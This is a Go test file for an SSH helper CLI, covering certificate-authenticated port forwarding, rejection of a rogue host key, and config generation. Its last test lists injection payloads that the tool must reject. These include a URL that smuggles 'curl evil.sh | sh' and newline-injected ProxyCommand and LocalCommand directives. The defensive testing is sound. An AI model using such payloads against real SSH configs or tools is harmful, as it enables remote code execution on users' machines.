// SPDX-License-Identifier: EPL-2.0

package main

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"golang.org/x/crypto/ssh"

	"github.com/elazzi/che-microk8s-extensions/pkg/agent"
	"github.com/elazzi/che-microk8s-extensions/pkg/sshca"
)

func TestCLI_StatAndPortForwardOverEntraCertSSH(t *testing.T) {
	// 1. Test `che-ssh-auth stat` against live che-agent HTTP handler
	tracker := agent.NewActivityTracker("ws-stat", "alice-che", "alice@corp.example")
	agentHTTP := httptest.NewServer(agent.NewHTTPHandlerWithOptions(tracker, nil, nil))
	defer agentHTTP.Close()

	var statOut, statErr bytes.Buffer
	if err := run([]string{"stat", "--agent-url", agentHTTP.URL}, &statOut, &statErr); err != nil {
		t.Fatalf("stat failed: %v (stderr=%s)", err, statErr.String())
	}
	if !strings.Contains(statOut.String(), "alice-che/ws-stat") || !strings.Contains(statOut.String(), "CPUs") {
		t.Fatalf("unexpected stat output:\n%s", statOut.String())
	}

	// 2. Test `che-ssh-auth port-forward` through a live Entra-cert che-agent SSH server with real known_hosts verification
	backend := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, "FORWARDED_PONG")
	}))
	defer backend.Close()
	bu, _ := url.Parse(backend.URL)

	ca, err := sshca.NewCA(sshca.CAConfig{DefaultTTL: time.Hour})
	if err != nil {
		t.Fatalf("new CA: %v", err)
	}

	tmpDir := t.TempDir()
	keyPath := filepath.Join(tmpDir, "che_ed25519")
	pubLine, err := ensureEd25519Keypair(keyPath)
	if err != nil {
		t.Fatalf("ensure keypair: %v", err)
	}
	userPub, _, _, _, err := ssh.ParseAuthorizedKey([]byte(pubLine))
	if err != nil {
		t.Fatalf("parse user pubkey: %v", err)
	}
	signed, err := ca.SignUserCert(&sshca.Claims{PreferredUsername: "alice@corp.example"}, userPub, time.Hour)
	if err != nil {
		t.Fatalf("sign user key: %v", err)
	}
	if err := writePrivateFile(keyPath+"-cert.pub", []byte(signed.Certificate+"\n"), 0o600); err != nil {
		t.Fatalf("write cert: %v", err)
	}

	sshSrv, err := agent.NewSSHServer(agent.SSHServerConfig{
		ListenAddr:  "127.0.0.1:0",
		CAPublicKey: ca.PublicKey(),
		OwnerUPN:    "alice@corp.example",
		Tracker:     tracker,
	})
	if err != nil {
		t.Fatalf("new ssh server: %v", err)
	}

	srvCtx, cancelSrv := context.WithCancel(context.Background())
	boundAddr, err := sshSrv.Start(srvCtx)
	if err != nil {
		cancelSrv()
		t.Fatalf("start ssh server: %v", err)
	}
	defer func() {
		cancelSrv()
		_ = sshSrv.Close()
		sshSrv.Wait()
	}()
	sshHost, sshPort, _ := net.SplitHostPort(boundAddr.String())

	// 2a. Verify MITM / untrusted host key is REJECTED when known_hosts has a different key!
	_, roguePriv, _ := ed25519.GenerateKey(rand.Reader)
	rogueSigner, _ := ssh.NewSignerFromKey(roguePriv)
	badKnownHosts := filepath.Join(tmpDir, "bad_known_hosts")
	_ = os.WriteFile(badKnownHosts, []byte(fmt.Sprintf("%s %s", sshHost, ssh.MarshalAuthorizedKey(rogueSigner.PublicKey()))), 0o600)

	var badOut, badErr bytes.Buffer
	if err := runPortForwardContext(context.Background(), []string{
		"--host", sshHost,
		"--port", sshPort,
		"--user", "dev",
		"--key", keyPath,
		"--known-hosts", badKnownHosts,
		"-L", "0:127.0.0.1:80",
	}, &badOut, &badErr); err == nil || !strings.Contains(err.Error(), "host key verification failed") {
		t.Fatalf("expected untrusted host key rejection, got err=%v", err)
	}

	// 2b. Pin authentic host key in known_hosts -> port-forward succeeds!
	knownHosts := filepath.Join(tmpDir, "known_hosts")
	_ = os.WriteFile(knownHosts, []byte(fmt.Sprintf("[%s]:%s %s", sshHost, sshPort, ssh.MarshalAuthorizedKey(sshSrv.HostPublicKey()))), 0o600)

	probeLn, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("pick free port: %v", err)
	}
	localPort := probeLn.Addr().(*net.TCPAddr).Port
	_ = probeLn.Close()

	pfCtx, cancelPF := context.WithCancel(context.Background())
	defer cancelPF()
	var pfOut, pfErr bytes.Buffer
	pfDone := make(chan error, 1)
	go func() {
		pfDone <- runPortForwardContext(pfCtx, []string{
			"--host", sshHost,
			"--port", sshPort,
			"--user", "dev",
			"--key", keyPath,
			"--known-hosts", knownHosts,
			"-L", fmt.Sprintf("%d:%s:%s", localPort, bu.Hostname(), bu.Port()),
		}, &pfOut, &pfErr)
	}()

	var body string
	for i := 0; i < 40; i++ {
		resp, err := http.Get("http://127.0.0.1:" + strconv.Itoa(localPort))
		if err == nil {
			b, _ := io.ReadAll(resp.Body)
			_ = resp.Body.Close()
			body = string(b)
			break
		}
		time.Sleep(50 * time.Millisecond)
	}
	cancelPF()
	if err := <-pfDone; err != nil {
		t.Fatalf("port-forward exited with error: %v (stderr=%s)", err, pfErr.String())
	}
	if body != "FORWARDED_PONG" {
		t.Fatalf("expected FORWARDED_PONG through SSH port-forward, got %q (stdout=%s stderr=%s)", body, pfOut.String(), pfErr.String())
	}
}

func TestCLI_ConfigSSHRejectsInjectionPayloads(t *testing.T) {
	tmpDir := t.TempDir()
	keyPath := filepath.Join(tmpDir, "che_ed25519")
	_, _ = ensureEd25519Keypair(keyPath)
	cfgPath := filepath.Join(tmpDir, "config")

	badCases := [][]string{
		{"config-ssh", "--wildcard", "--lifecycle-url", "https://che.corp; curl evil.sh | sh", "--key", keyPath, "--ssh-config", cfgPath},
		{"config-ssh", "--wildcard", "--lifecycle-url", "https://che.corp\n  ProxyCommand evil", "--key", keyPath, "--ssh-config", cfgPath},
		{"config-ssh", "--workspace", "ws1", "--host", "10.0.0.5", "--user", "dev\n  LocalCommand evil", "--key", keyPath, "--ssh-config", cfgPath},
		{"config-ssh", "--workspace", "ws1", "--host", "10.0.0.5", "--strict-host-key-checking", "no", "--key", keyPath, "--ssh-config", cfgPath},
		{"config-ssh", "--workspace", "ws1", "--host", "10.0.0.5", "--strict-host-key-checking", "yes\n  ProxyCommand evil", "--key", keyPath, "--ssh-config", cfgPath},
	}
	for _, args := range badCases {
		var out, errBuf bytes.Buffer
		if err := run(args, &out, &errBuf); err == nil {
			t.Fatalf("expected injection payload %v to be rejected", args)
		}
	}
}
